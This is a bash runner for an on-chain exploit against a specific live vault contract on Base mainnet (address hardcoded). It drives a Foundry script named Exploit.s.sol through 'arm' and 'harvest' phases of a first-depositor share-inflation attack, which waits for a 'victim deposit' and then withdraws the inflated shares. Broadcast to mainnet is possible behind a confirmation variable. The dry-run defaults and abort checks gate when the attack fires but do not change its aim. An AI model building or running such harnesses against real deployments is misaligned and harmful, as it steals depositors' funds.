#!/usr/bin/env bash
# EX-29 Infinite Trading Protocol (Base 8453) guarded runner.
# Default: read-only preflight/dry-run (NO broadcast). Broadcast requires --broadcast AND
# CONFIRM_BROADCAST=YES_BROADCAST_EX29. No keys/RPC URLs are stored in this package.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; fi
if [ "${1:-}" = "--dry-run" ] || [ -z "${1:-}" ]; then MODE="dry-run"; fi
if [ "${1:-}" != "" ] && [ "${1:-}" != "--broadcast" ] && [ "${1:-}" != "--dry-run" ]; then echo "usage: $0 [--dry-run|--broadcast]"; exit 2; fi

: "${RPC_URL:?ABORT: export RPC_URL (Base mainnet RPC, chain id 8453)}"
PHASE="${EX29_PHASE:-preflight}"
case "$PHASE" in preflight|arm|harvest) ;; *) echo "ABORT: EX29_PHASE must be preflight|arm|harvest" >&2; exit 2;; esac
VAULT="${EX29_VAULT:-0xa1bCA9F6d9618348e7C33284082e2959a3449aA8}"
IMPL="0x1c0d7650e200199395b1b5ab109f7914d13d724d"
IMPL_SLOT="0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL" 2>/dev/null || true)"
[ "$CHAIN_ID" = "8453" ] || { echo "ABORT: chain-id '$CHAIN_ID' != 8453 (Base)" >&2; exit 1; }

BLOCK="$(cast block-number --rpc-url "$RPC_URL")"
IMPL_NOW="$(cast storage "$VAULT" "$IMPL_SLOT" --rpc-url "$RPC_URL" | sed -E 's/^0x0+//' | tr 'A-F' 'a-f')"
[ "$IMPL_NOW" = "${IMPL#0x}" ] || { echo "ABORT: proxy implementation is 0x$IMPL_NOW != expected $IMPL (state changed)" >&2; exit 1; }
TS="$(cast call "$VAULT" 'totalShares()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
TL="$(cast call "$VAULT" 'totalLiquidity()(uint128)' --rpc-url "$RPC_URL" | awk '{print $1}')"
OWNER="$(cast call "$VAULT" 'owner()(address)' --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "PREFLIGHT chain=$CHAIN_ID block=$BLOCK phase=$PHASE vault=$VAULT impl=$IMPL totalShares=$TS totalLiquidity=$TL owner=$OWNER"

if [ "$PHASE" = "preflight" ]; then
  echo "ABORT: NO-GO: live unseeded vaults have totalShares=0 and totalLiquidity=0; no victim deposit exists to trigger first-depositor share inflation. Expected net now = \$0. See ../REPORT.md." >&2
  exit 1
fi

if [ "$PHASE" = "arm" ]; then
  [ "$TS" = "0" ] || { echo "ABORT: totalShares=$TS != 0; vault already seeded, first-depositor condition gone" >&2; exit 1; }
  [ "$TL" = "0" ] || { echo "ABORT: totalLiquidity=$TL != 0; unexpected existing liquidity" >&2; exit 1; }
  if [ "$MODE" = "dry-run" ]; then
    if [ -n "${PRIVATE_KEY:-}" ]; then
      echo "DRY-RUN: forge script simulation (no --broadcast) phase=arm"
      EX29_PHASE=arm EX29_VAULT="$VAULT" EX29_DRY_RUN=1 forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" -vvvv
    else
      echo "DRY-RUN: PRIVATE_KEY not set -> read-only preflight-only script (no signing)"
      EX29_PHASE=arm EX29_VAULT="$VAULT" EX29_PREFLIGHT_ONLY=1 forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" -vvvv
    fi
    echo "NOTE: arm is NOT profitable now; it only locks donation capital and waits for an unpredictable victim deposit."
    exit 0
  fi
  [ "${CONFIRM_BROADCAST:-}" = "YES_BROADCAST_EX29" ] || { echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX29" >&2; exit 1; }
  : "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally for broadcast (never in a file)}"
  SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
  T0="$(cast call "$VAULT" 'token0()(address)' --rpc-url "$RPC_URL" | awk '{print $1}')"
  T1="$(cast call "$VAULT" 'token1()(address)' --rpc-url "$RPC_URL" | awk '{print $1}')"
  NEED0="${EX29_NEED0:-50000000000000000200}"
  NEED1="${EX29_NEED1:-1000000000000000001}"
  B0="$(cast call "$T0" 'balanceOf(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
  B1="$(cast call "$T1" 'balanceOf(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
  python3 - "$B0" "$NEED0" "$B1" "$NEED1" <<'PY' || exit 1
import sys
b0,n0,b1,n1=map(int,sys.argv[1:5])
if b0<n0 or b1<n1: raise SystemExit(f"ABORT: sender token balances {b0}/{b1} < required seed+donation {n0}/{n1}")
PY
  echo "BROADCAST ENABLED phase=arm chain=8453 sender=$SENDER vault=$VAULT; private sequencer RPC via RPC_URL"
  EX29_PHASE=arm EX29_VAULT="$VAULT" forge script script/Exploit.s.sol:Exploit --rpc-url "$RPC_URL" --broadcast --slow -vvvv
  exit 0
fi

# harvest phase
if [ "$MODE" = "dry-run" ] && [ -z "${PRIVATE_KEY:-}" ]; then
  echo "ABORT: harvest dry-run needs PRIVATE_KEY in env to derive sender and read userShares(sender)" >&2; exit 1
fi
: "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally (never in a file)}"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
SH="$(cast call "$VAULT" 'userShares(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "PREFLIGHT harvest sender=$SENDER userShares=$SH"
[ "$SH" != "0" ] || { echo "ABORT: sender holds 0 vault shares; nothing to harvest (no prior arm)" >&2; exit 1; }
if [ "$MODE" = "dry-run" ]; then
  echo "DRY-RUN: forge script simulation (no --broadcast) phase=harvest"
  EX29_PHASE=harvest EX29_VAULT="$VAULT" EX29_DRY_RUN=1 forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" -vvvv
  exit 0
fi
[ "${CONFIRM_BROADCAST:-}" = "YES_BROADCAST_EX29" ] || { echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX29" >&2; exit 1; }
echo "BROADCAST ENABLED phase=harvest chain=8453 sender=$SENDER vault=$VAULT shares=$SH; private sequencer RPC via RPC_URL"
EX29_PHASE=harvest EX29_VAULT="$VAULT" forge script script/Exploit.s.sol:Exploit --rpc-url "$RPC_URL" --broadcast --slow -vvvv
